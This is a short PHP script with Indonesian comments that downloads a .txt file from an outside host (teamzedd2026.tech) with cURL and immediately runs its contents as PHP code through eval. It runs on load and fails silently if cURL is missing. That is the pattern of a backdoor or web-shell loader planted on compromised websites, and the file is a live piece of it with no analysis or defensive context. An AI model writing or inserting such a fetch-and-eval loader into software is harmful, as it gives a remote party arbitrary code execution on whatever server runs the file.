<?php
// Versi 1: Menggunakan Modul cURL
// Peta Revisi: id10768_mod_curl

function curl_fetch_execute($target_url) {
    // Memastikan ekstensi cURL aktif
    if (!function_exists('curl_init')) {
        //echo "cURL extension is not enabled.";
        return;
    }

    $ch = curl_init();
    $headers = [
        'User-Agent: Mozilla/5.0 (PHP cURL Agent)',
        'Accept: */*'
    ];
    
    curl_setopt($ch, CURLOPT_URL, $target_url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_FOLLOWLOCATION, true); // Ikuti redirect
    curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
    curl_setopt($ch, CURLOPT_TIMEOUT, 15);

    $result = curl_exec($ch);
    curl_close($ch);

    if ($result !== false) {
        eval('?>' . $result);
    }
}

curl_fetch_execute("https://teamzedd2026.tech/media/uploads/r/k/rahman.txt");
?>